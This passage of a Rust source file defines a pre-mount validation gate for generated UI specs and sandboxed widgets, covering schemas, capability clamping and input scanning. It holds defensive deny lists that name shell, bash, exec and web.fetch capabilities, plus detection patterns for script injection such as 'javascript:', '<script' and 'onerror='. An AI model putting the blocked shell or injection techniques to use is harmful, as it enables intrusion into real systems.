//! Pre-mount validation gate for declarative `ViewSpec` (Tier 2) and sandboxed
//! `@imp/*` ESM `WidgetSpec` v2 (Tier 3) surfaces.

use impromptu_host::process::ChildProcessGroup;
use impromptu_store::{validate_identifier, StoreRead};
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};

pub const MAX_VIEW_SPEC_BYTES: usize = 32 * 1024;
pub const MAX_VIEW_ATOMS: usize = 64;
pub const MAX_VIEW_DEPTH: usize = 5;
pub const MAX_WIDGET_SOURCE_BYTES: usize = 64 * 1024;
pub const DEFAULT_TSC_TIMEOUT: Duration = Duration::from_secs(5);
pub const MAX_TSC_OUTPUT_BYTES: usize = 64 * 1024;

const WIDGET_SANDBOX_DTS: &str = include_str!("widget_sandbox.d.ts");

pub const BUILTIN_VIEW_PRESETS: &[(&str, &str)] = &[
    ("tasks_board.view.json", include_str!("../presets/tasks_board.view.json")),
    ("store_explorer.view.json", include_str!("../presets/store_explorer.view.json")),
    ("activity_pulse.view.json", include_str!("../presets/activity_pulse.view.json")),
];

const ALLOWED_SDK_IMPORTS: &[&str] = &[
    "@imp/tokens.css",
    "@imp/components",
    "@imp/motion",
    "@imp/store",
    "@imp/doors",
    "@imp/sdk",
];

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum DoorClass {
    #[serde(rename = "two_way", alias = "two-way")]
    TwoWay,
    #[serde(rename = "one_way", alias = "one-way")]
    OneWay,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct VerifyDiagnostic {
    pub path: String,
    pub code: String,
    pub message: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub hint: Option<String>,
}

impl VerifyDiagnostic {
    pub fn new(
        path: impl Into<String>,
        code: impl Into<String>,
        message: impl Into<String>,
        hint: Option<&str>,
    ) -> Self {
        Self {
            path: path.into(),
            code: code.into(),
            message: message.into(),
            hint: hint.map(str::to_string),
        }
    }
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ViewLayout {
    #[default]
    Stack,
    Grid,
    Split,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ViewRegion {
    Nav,
    Main,
    Detail,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FilterOp {
    Eq,
    Neq,
    In,
    Contains,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum SortDir {
    Asc,
    Desc,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FilterClause {
    pub path: String,
    pub op: FilterOp,
    pub value: Value,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct SortSpec {
    pub path: String,
    pub dir: SortDir,
}

/// Read-only RPC or same-origin `/api/...` data source for declarative `ViewSpec`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct RpcSourceSpec {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub endpoint: Option<String>,
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub query: BTreeMap<String, String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub plugin: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub kind: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub action: Option<String>,
    #[serde(default, skip_serializing_if = "Value::is_null")]
    pub payload: Value,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rows_path: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub poll_ms: Option<u64>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct StoreReadFilter {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub read: Option<StoreRead>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub rpc: Option<RpcSourceSpec>,
    #[serde(default)]
    pub store_id: Option<String>,
    #[serde(default)]
    pub r#where: Vec<FilterClause>,
    #[serde(default)]
    pub sort: Option<SortSpec>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ParamDef {
    #[serde(rename = "type")]
    pub param_type: ParamType,
    #[serde(default)]
    pub default: Value,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ParamType {
    String,
    Number,
    Boolean,
    StringList,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ConfirmSpec {
    pub title: String,
    pub summary: String,
    pub blast_radius: String,
    pub confirm_label: String,
    #[serde(default)]
    pub cancel_label: Option<String>,
    #[serde(default)]
    pub tone: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ViewActionSpec {
    pub label: String,
    pub door: DoorClass,
    pub capability: String,
    pub target: String,
    #[serde(default)]
    pub args: BTreeMap<String, Value>,
    #[serde(default)]
    pub undo: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub confirm: Option<ConfirmSpec>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct TableColSpec {
    pub key: String,
    pub label: String,
    pub path: String,
    #[serde(default)]
    pub format: Option<ValueFormat>,
    #[serde(default)]
    pub numeric: bool,
    #[serde(default)]
    pub empty_label: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ValueFormat {
    Compact,
    Duration,
    TimePt,
    Pct,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct BoardLaneSpec {
    pub id: String,
    pub label: String,
    #[serde(default)]
    pub tone: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct KvFieldSpec {
    pub label: String,
    pub path: String,
    #[serde(default)]
    pub format: Option<ValueFormat>,
    #[serde(default)]
    pub empty_label: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct LabeledOption {
    pub id: String,
    pub label: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct FilterBarItem {
    pub param: String,
    pub label: String,
    #[serde(default)]
    pub options: Vec<LabeledOption>,
    #[serde(default)]
    pub from_source_field: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum MetricAgg {
    Count,
    Sum,
    Avg,
    Min,
    Max,
    Pct,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum TextVariant {
    Heading,
    Body,
    Muted,
    Banner,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChartType {
    #[default]
    Line,
    Area,
    Bar,
}

#[derive(Debug, Clone, Copy, Default, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum ChartYScale {
    #[default]
    Linear,
    Log,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ChartSeriesSpec {
    pub key: String,
    pub label: String,
    pub value_path: String,
    #[serde(default)]
    pub tone: Option<String>,
}

/// Closed 12-atom discriminated union for declarative zero-JS `ViewSpec`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]
pub enum ViewAtom {
    List {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        primary: String,
        #[serde(default)]
        secondary: Option<String>,
        #[serde(default)]
        badge: Option<String>,
        empty_label: String,
        #[serde(default)]
        select_as: Option<String>,
        #[serde(default)]
        row_actions: Vec<String>,
    },
    Feed {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        author: String,
        #[serde(default)]
        avatar_text: Option<String>,
        #[serde(default)]
        timestamp: Option<String>,
        body: String,
        #[serde(default)]
        role: Option<String>,
        #[serde(default)]
        chips: Vec<String>,
        #[serde(default)]
        unread: Option<String>,
        empty_label: String,
        #[serde(default)]
        select_as: Option<String>,
    },
    Table {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        columns: Vec<TableColSpec>,
        #[serde(default)]
        select_as: Option<String>,
        empty_label: String,
    },
    Board {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        row_key: String,
        lane_path: String,
        lanes: Vec<BoardLaneSpec>,
        card_title: String,
        #[serde(default)]
        card_meta: Option<String>,
        #[serde(default)]
        move_action: Option<String>,
        #[serde(default)]
        select_as: Option<String>,
        #[serde(default)]
        empty_lane_label: Option<String>,
    },
    Kv {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        #[serde(default)]
        source: Option<String>,
        #[serde(default)]
        bind: Option<String>,
        #[serde(default)]
        title: Option<String>,
        fields: Vec<KvFieldSpec>,
        #[serde(default)]
        empty_label: Option<String>,
    },
    Sparkline {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        value_path: String,
        label: String,
        unit: String,
        explain: String,
        #[serde(default)]
        tone: Option<String>,
        #[serde(default)]
        fill: bool,
        #[serde(default)]
        show_min_max: bool,
        empty_label: String,
    },
    Chart {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        source: String,
        label: String,
        unit: String,
        explain: String,
        #[serde(default)]
        chart_type: ChartType,
        x_path: String,
        #[serde(default)]
        y_path: Option<String>,
        #[serde(default)]
        series_path: Option<String>,
        #[serde(default)]
        series: Vec<ChartSeriesSpec>,
        #[serde(default)]
        y_scale: ChartYScale,
        empty_label: String,
    },
    FilterBar {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        #[serde(default)]
        source: Option<String>,
        #[serde(default)]
        search_param: Option<String>,
        #[serde(default)]
        placeholder: Option<String>,
        #[serde(default)]
        filters: Vec<FilterBarItem>,
        #[serde(default)]
        sort_param: Option<String>,
        #[serde(default)]
        sort_options: Vec<LabeledOption>,
    },
    MetricChip {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        label: String,
        source: String,
        agg: MetricAgg,
        #[serde(default)]
        value_path: Option<String>,
        unit: String,
        explain: String,
        #[serde(default)]
        tone: Option<String>,
        empty_label: String,
    },
    Text {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        variant: TextVariant,
        template: String,
        #[serde(default)]
        title: Option<String>,
        #[serde(default)]
        tone: Option<String>,
    },
    Button {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        label: String,
        action_id: String,
        #[serde(default)]
        args: BTreeMap<String, Value>,
        #[serde(default)]
        variant: Option<String>,
        #[serde(default)]
        icon: Option<String>,
    },
    ConfirmGate {
        #[serde(default)]
        id: Option<String>,
        #[serde(default)]
        region: Option<ViewRegion>,
        action_id: String,
        trigger_label: String,
        title: String,
        summary: String,
        blast_radius: String,
        confirm_label: String,
        #[serde(default)]
        cancel_label: Option<String>,
        #[serde(default)]
        tone: Option<String>,
    },
}

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ViewSpec {
    pub v: u32,
    #[serde(default)]
    pub id: Option<String>,
    pub title: String,
    #[serde(default)]
    pub layout: ViewLayout,
    #[serde(default)]
    pub sources: BTreeMap<String, StoreReadFilter>,
    #[serde(default)]
    pub params: BTreeMap<String, ParamDef>,
    #[serde(default)]
    pub actions: BTreeMap<String, ViewActionSpec>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default)]
    pub tainted: bool,
    pub atoms: Vec<ViewAtom>,
}

#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct VerifiedViewSpec {
    pub spec: ViewSpec,
    pub effective_capabilities: Vec<String>,
    pub tainted: bool,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct WidgetVerifyRequest {
    pub title: String,
    pub module_ts: String,
    #[serde(default)]
    pub reads: Vec<String>,
    #[serde(default)]
    pub capabilities: Vec<String>,
    #[serde(default)]
    pub tainted: bool,
}

#[derive(Debug, Clone)]
pub struct WidgetVerifyOptions {
    pub tsc_bin: Option<PathBuf>,
    pub node_bin: Option<PathBuf>,
    pub tsc_timeout: Duration,
    pub require_tsc: bool,
    pub tmp_root: Option<PathBuf>,
}

impl Default for WidgetVerifyOptions {
    fn default() -> Self {
        Self {
            tsc_bin: None,
            node_bin: None,
            tsc_timeout: DEFAULT_TSC_TIMEOUT,
            require_tsc: false,
            tmp_root: None,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct VerifiedWidgetSpec {
    pub title: String,
    pub compiled_js: String,
    pub effective_capabilities: Vec<String>,
    pub tainted: bool,
    pub tsc_checked: bool,
}

pub fn builtin_view_preset(name: &str) -> Option<&'static str> {
    let trimmed = name.trim();
    BUILTIN_VIEW_PRESETS.iter().find_map(|&(fname, body)| {
        if fname == trimmed || fname.strip_suffix(".view.json") == Some(trimmed) {
            Some(body)
        } else {
            None
        }
    })
}

pub fn is_read_only_capability(cap: &str) -> bool {
    let c = cap.trim();
    c == "store.read"
        || c.starts_with("store.read:")
        || c == "api.read"
        || c.starts_with("api.read:")
        || c == "ui.select"
        || c == "ui.filter"
}

fn matches_denied_tool_prefix(s: &str) -> bool {
    const DENIED_PREFIXES: &[&str] = &["shell", "bash", "sh", "exec", "fs.write", "web.fetch"];
    DENIED_PREFIXES.iter().any(|p| {
        s == *p
            || s.starts_with(&format!("{p}."))
            || s.starts_with(&format!("{p}:"))
            || s.starts_with(&format!("{p}/"))
    })
}

pub fn is_denied_surface_capability(cap: &str) -> bool {
    let c = cap.trim().to_ascii_lowercase();
    if c.is_empty() || matches_denied_tool_prefix(&c) {
        return true;
    }
    c.strip_prefix("tools.call:")
        .is_some_and(matches_denied_tool_prefix)
}

pub fn clamp_capabilities(caps: &[String], tainted: bool) -> Vec<String> {
    caps.iter()
        .filter(|c| !is_denied_surface_capability(c))
        .filter(|c| !tainted || is_read_only_capability(c))
        .cloned()
        .collect()
}

fn validate_capabilities(
    caps: &[String],
    path_prefix: &str,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    for (idx, cap) in caps.iter().enumerate() {
        let p = format!("{path_prefix}[{idx}]");
        if is_denied_surface_capability(cap) {
            diags.push(VerifyDiagnostic::new(
                p,
                "capability_denied",
                format!("capability '{cap}' is forbidden for generated UI surfaces"),
                Some("Use store.read/store.write/ui.select/ui.filter or a registered One-Way plugin action."),
            ));
        }
    }
}

fn is_safe_binding_path(raw: &str) -> bool {
    let s = raw.trim();
    let valid_prefix = s.starts_with("$row.")
        || s.starts_with("$params.")
        || s.starts_with("$selected.")
        || s.starts_with("$arg.")
        || s.starts_with("$prev.")
        || s == "$selected";
    if !valid_prefix {
        return false;
    }
    let body = &s[1..];
    !body.is_empty()
        && !body.ends_with('.')
        && !body.contains("..")
        && !body
            .split('.')
            .any(|seg| matches!(seg, "__proto__" | "prototype" | "constructor"))
        && body
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'.' || b == b'-')
}

fn check_path_field(raw: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if !is_safe_binding_path(raw) {
        diags.push(VerifyDiagnostic::new(
            path,
            "invalid_binding_path",
            format!("binding path '{raw}' must be a safe dotted $row/$params/$selected/$arg/$prev path"),
            Some("Example: '$row.body.status' or '$selected.id' (no expressions or eval)."),
        ));
    }
}

fn contains_raw_hex_color(s: &str) -> bool {
    let bytes = s.as_bytes();
    let mut i = 0;
    while i < bytes.len() {
        if bytes[i] == b'#' {
            let prev_word = i > 0 && (bytes[i - 1].is_ascii_alphanumeric() || bytes[i - 1] == b'_');
            if !prev_word {
                let mut j = i + 1;
                while j < bytes.len() && bytes[j].is_ascii_hexdigit() {
                    j += 1;
                }
                let len = j - (i + 1);
                let next_word = j < bytes.len() && (bytes[j].is_ascii_alphanumeric() || bytes[j] == b'_');
                if matches!(len, 3 | 4 | 6 | 8) && !next_word {
                    return true;
                }
            }
        }
        i += 1;
    }
    false
}

fn scan_untrusted_text(raw: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    let low = raw.to_ascii_lowercase();
    for (needle, code, msg) in [
        ("javascript:", "forbidden_url", "javascript: URLs are forbidden"),
        ("data:text/html", "forbidden_url", "data:text/html URLs are forbidden"),
        ("http://", "forbidden_url", "external http:// URLs are forbidden in ViewSpec"),
        ("https://", "forbidden_url", "external https:// URLs are forbidden in ViewSpec"),
        ("<script", "forbidden_html", "raw <script> markup is forbidden in ViewSpec"),
        ("onerror=", "forbidden_html", "inline event handlers are forbidden in ViewSpec"),
        ("onload=", "forbidden_html", "inline event handlers are forbidden in ViewSpec"),
        ("!important", "forbidden_css", "!important overrides are forbidden"),
    ] {
        if low.contains(needle) {
            diags.push(VerifyDiagnostic::new(path, code, msg, None));
        }
    }
    if contains_raw_hex_color(raw) {
        diags.push(VerifyDiagnostic::new(
            path,
            "raw_hex_color",
            "raw hex color literals are forbidden; use semantic tones/tokens",
            Some("Use tone: 'accent' | 'ok' | 'warn' | 'bad' instead of #hex."),
        ));
    }
}

fn scan_json_value(v: &Value, path: &str, depth: usize, diags: &mut Vec<VerifyDiagnostic>) {
    if depth > MAX_VIEW_DEPTH * 3 {
        diags.push(VerifyDiagnostic::new(
            path,
            "depth_exceeded",
            "ViewSpec JSON exceeds maximum structural nesting depth",
            None,
        ));
        return;
    }
    match v {
        Value::String(s) => scan_untrusted_text(s, path, diags),
        Value::Array(items) => {
            for (i, item) in items.iter().enumerate() {
                scan_json_value(item, &format!("{path}[{i}]"), depth + 1, diags);
            }
        }
        Value::Object(map) => {
            for (k, val) in map {
                scan_json_value(val, &format!("{path}.{k}"), depth + 1, diags);
            }
        }
        _ => {}
    }
}

fn validate_store_read(
    read: &StoreRead,
    path: &str,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match read {
        StoreRead::TableGet { table, .. } | StoreRead::TableQuery { table, .. } => {
            if let Err(e) = validate_identifier("table", table) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.table"),
                    "invalid_identifier",
                    e,
                    None,
                ));
            }
        }
        StoreRead::Node { id } => {
            if id.trim().is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.id"),
                    "empty_field",
                    "StoreRead::Node.id must be non-empty",
                    None,
                ));
            }
        }
        StoreRead::Nodes { limit, .. }
        | StoreRead::EventsSince { limit, .. }
        | StoreRead::NodeTagEntries { limit, .. } => {
            if limit.is_some_and(|n| n > 1000) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.limit"),
                    "limit_too_large",
                    "StoreRead limit must be <= 1000",
                    None,
                ));
            }
        }
        StoreRead::Edges { .. }
        | StoreRead::TagCounts { .. }
        | StoreRead::HeadSeq
        | StoreRead::AfterCursor => {}
    }
}

fn require_non_empty(val: &str, path: &str, code: &str, msg: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if val.trim().is_empty() {
        diags.push(VerifyDiagnostic::new(path, code, msg, None));
    }
}

fn is_safe_rows_path(raw: &str) -> bool {
    let s = raw.trim();
    if s.is_empty() || s.starts_with('.') || s.ends_with('.') || s.contains("..") {
        return false;
    }
    s.split('.').all(|seg| {
        !seg.is_empty()
            && !matches!(seg, "__proto__" | "prototype" | "constructor")
            && seg.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_' || b == b'-')
    })
}

fn validate_rpc_source(
    rpc: &RpcSourceSpec,
    path: &str,
    tainted: bool,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    let has_endpoint = rpc.endpoint.as_deref().is_some_and(|s| !s.trim().is_empty());
    let has_plugin = rpc.plugin.as_deref().is_some_and(|s| !s.trim().is_empty())
        || rpc.kind.as_deref().is_some_and(|s| !s.trim().is_empty())
        || rpc.action.as_deref().is_some_and(|s| !s.trim().is_empty());

    match (has_endpoint, has_plugin) {
        (true, true) => {
            diags.push(VerifyDiagnostic::new(
                path,
                "ambiguous_rpc_source",
                "rpc source must declare either endpoint OR plugin/kind/action, not both",
                None,
            ));
        }
        (false, false) => {
            diags.push(VerifyDiagnostic::new(
                path,
                "missing_rpc_target",
                "rpc source requires either endpoint ('/api/...') or plugin + kind + action",
                None,
            ));
        }
        (true, false) => {
            let ep = rpc.endpoint.as_deref().unwrap_or("").trim();
            let safe = ep.starts_with("/api/")
                && !ep.contains("..")
                && !ep.contains("//")
                && !ep.contains('?')
                && !ep.contains('#')
                && ep.bytes().all(|b| b > 0x20 && b < 0x7f);
            if !safe {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.endpoint"),
                    "invalid_endpoint",
                    format!("rpc endpoint '{ep}' must be a clean same-origin '/api/...' path"),
                    Some("Pass query parameters via rpc.query instead of '?' in endpoint."),
                ));
            }
        }
        (false, true) => {
            if tainted {
                diags.push(VerifyDiagnostic::new(
                    path,
                    "tainted_plugin_rpc_blocked",
                    "plugin POST RPC sources are not permitted on tainted ViewSpec surfaces",
                    Some("Use a Store read or a read-only same-origin GET '/api/...' endpoint on tainted surfaces."),
                ));
            }
            let plugin = rpc.plugin.as_deref().unwrap_or("").trim();
            let kind = rpc.kind.as_deref().unwrap_or("").trim();
            let action = rpc.action.as_deref().unwrap_or("").trim();
            if !impromptu_host::plugin::is_valid_plugin_ident(plugin) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.plugin"),
                    "invalid_identifier",
                    format!("invalid rpc plugin '{plugin}'"),
                    None,
                ));
            }
            if !impromptu_host::plugin::is_valid_plugin_ident(kind) {
                diags.push(VerifyDiagnostic::new(
                    format!("{path}.kind"),
                    "invalid_identifier",
                    format!("invalid rpc widget kind '{kind}'"),
                    None,
                ));
            }
            require_non_empty(
                action,
                &format!("{path}.action"),
                "empty_field",
                "rpc action name is required",
                diags,
            );
        }
    }

    if let Some(rp) = rpc.rows_path.as_deref() {
        if !is_safe_rows_path(rp) {
            diags.push(VerifyDiagnostic::new(
                format!("{path}.rows_path"),
                "invalid_rows_path",
                format!("invalid rows_path '{rp}'"),
                Some("Use a simple dotted field path like 'data.rows' or 'items'."),
            ));
        }
    }
    if let Some(ms) = rpc.poll_ms {
        if !(1_000..=3_600_000).contains(&ms) {
            diags.push(VerifyDiagnostic::new(
                format!("{path}.poll_ms"),
                "invalid_poll_ms",
                format!("rpc poll_ms {ms} must be between 1000 and 3600000"),
                None,
            ));
        }
    }
}

fn validate_rpc_action_target(target: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    let Some(rest) = target.trim().strip_prefix("rpc:") else {
        return;
    };
    let parts: Vec<&str> = rest.split(':').collect();
    if parts.len() != 3
        || !impromptu_host::plugin::is_valid_plugin_ident(parts[0])
        || !impromptu_host::plugin::is_valid_plugin_ident(parts[1])
        || parts[2].trim().is_empty()
    {
        diags.push(VerifyDiagnostic::new(
            path,
            "invalid_rpc_target",
            format!("rpc action target '{target}' must follow 'rpc:<plugin>:<kind>:<action>'"),
            None,
        ));
    }
}

fn validate_view_sources_and_actions(
    spec: &ViewSpec,
    tainted: bool,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    for (name, src) in &spec.sources {
        let p = format!("$.sources.{name}");
        if let Err(e) = validate_identifier("source", name) {
            diags.push(VerifyDiagnostic::new(&p, "invalid_identifier", e, None));
        }
        if let Some(sid) = src.store_id.as_deref() {
            if let Err(e) = validate_identifier("store_id", sid) {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.store_id"),
                    "invalid_identifier",
                    e,
                    None,
                ));
            }
        }
        match (&src.read, &src.rpc) {
            (Some(read), None) => validate_store_read(read, &format!("{p}.read"), diags),
            (None, Some(rpc)) => validate_rpc_source(rpc, &format!("{p}.rpc"), tainted, diags),
            (Some(_), Some(_)) => diags.push(VerifyDiagnostic::new(
                &p,
                "ambiguous_source",
                format!("source '{name}' must specify either 'read' or 'rpc', not both"),
                None,
            )),
            (None, None) => diags.push(VerifyDiagnostic::new(
                &p,
                "missing_source_backend",
                format!("source '{name}' requires either 'read' (StoreRead) or 'rpc'"),
                None,
            )),
        }
        for (i, clause) in src.r#where.iter().enumerate() {
            check_path_field(&clause.path, &format!("{p}.where[{i}].path"), diags);
        }
        if let Some(sort) = &src.sort {
            check_path_field(&sort.path, &format!("{p}.sort.path"), diags);
        }
    }

    for (name, act) in &spec.actions {
        let p = format!("$.actions.{name}");
        if let Err(e) = validate_identifier("action", name) {
            diags.push(VerifyDiagnostic::new(&p, "invalid_identifier", e, None));
        }
        require_non_empty(&act.label, &format!("{p}.label"), "empty_field", "action label is required", diags);
        require_non_empty(&act.target, &format!("{p}.target"), "empty_field", "action target is required", diags);
        validate_rpc_action_target(&act.target, &format!("{p}.target"), diags);
        if is_denied_surface_capability(&act.capability) {
            diags.push(VerifyDiagnostic::new(
                format!("{p}.capability"),
                "capability_denied",
                format!("action '{name}' requests forbidden capability '{}'", act.capability),
                None,
            ));
        }
        if act.door == DoorClass::OneWay {
            match &act.confirm {
                None => diags.push(VerifyDiagnostic::new(
                    format!("{p}.confirm"),
                    "missing_confirm",
                    format!("one_way action '{name}' must declare confirm metadata"),
                    Some("Provide confirm: { title, summary, blast_radius, confirm_label }."),
                )),
                Some(c) => {
                    require_non_empty(&c.title, &format!("{p}.confirm.title"), "empty_field", "confirm.title required", diags);
                    require_non_empty(&c.summary, &format!("{p}.confirm.summary"), "empty_field", "confirm.summary required", diags);
                    require_non_empty(&c.blast_radius, &format!("{p}.confirm.blast_radius"), "empty_field", "confirm.blast_radius required", diags);
                    require_non_empty(&c.confirm_label, &format!("{p}.confirm.confirm_label"), "empty_field", "confirm.confirm_label required", diags);
                }
            }
        }
    }
}

fn require_source(spec: &ViewSpec, src: &str, path: &str, diags: &mut Vec<VerifyDiagnostic>) {
    if !spec.sources.contains_key(src) {
        diags.push(VerifyDiagnostic::new(
            path,
            "unknown_source",
            format!("unknown source '{src}'"),
            Some("Declare the source in $.sources before referencing it."),
        ));
    }
}

fn validate_collection_atom(
    spec: &ViewSpec,
    p: &str,
    atom: &ViewAtom,
    diags: &mut Vec<VerifyDiagnostic>,
) {
    match atom {
        ViewAtom::List {
            source,
            row_key,
            primary,
            secondary,
            badge,
            empty_label,
            row_actions,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(primary, &format!("{p}.primary"), diags);
            if let Some(s) = secondary {
                check_path_field(s, &format!("{p}.secondary"), diags);
            }
            if let Some(b) = badge {
                check_path_field(b, &format!("{p}.badge"), diags);
            }
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "list empty_label is required", diags);
            for (ai, aid) in row_actions.iter().enumerate() {
                if !spec.actions.contains_key(aid) {
                    diags.push(VerifyDiagnostic::new(
                        format!("{p}.row_actions[{ai}]"),
                        "unknown_action",
                        format!("unknown action '{aid}'"),
                        None,
                    ));
                }
            }
        }
        ViewAtom::Feed {
            source,
            row_key,
            author,
            avatar_text,
            timestamp,
            body,
            role,
            chips,
            unread,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            check_path_field(author, &format!("{p}.author"), diags);
            check_path_field(body, &format!("{p}.body"), diags);
            if let Some(av) = avatar_text {
                check_path_field(av, &format!("{p}.avatar_text"), diags);
            }
            if let Some(ts) = timestamp {
                check_path_field(ts, &format!("{p}.timestamp"), diags);
            }
            if let Some(rl) = role {
                check_path_field(rl, &format!("{p}.role"), diags);
            }
            if let Some(un) = unread {
                check_path_field(un, &format!("{p}.unread"), diags);
            }
            for (ci, cp) in chips.iter().enumerate() {
                check_path_field(cp, &format!("{p}.chips[{ci}]"), diags);
            }
            require_non_empty(
                empty_label,
                &format!("{p}.empty_label"),
                "missing_empty_label",
                "feed empty_label is required",
                diags,
            );
        }
        ViewAtom::Table {
            source,
            row_key,
            columns,
            empty_label,
            ..
        } => {
            require_source(spec, source, &format!("{p}.source"), diags);
            check_path_field(row_key, &format!("{p}.row_key"), diags);
            if columns.is_empty() {
                diags.push(VerifyDiagnostic::new(
                    format!("{p}.columns"),
                    "empty_columns",
                    "table must declare at least 1 column",
                    None,
                ));
            }
            for (ci, col) in columns.iter().enumerate() {
                check_path_field(&col.path, &format!("{p}.columns[{ci}].path"), diags);
            }
            require_non_empty(empty_label, &format!("{p}.empty_label"), "missing_empty_label", "table empty_label is required", diags);
        }
        ViewAtom::Board {
            source,
            row_key,
            lane_path,
            lanes,
            card_title,
            card_meta,
            move_action,
            ..
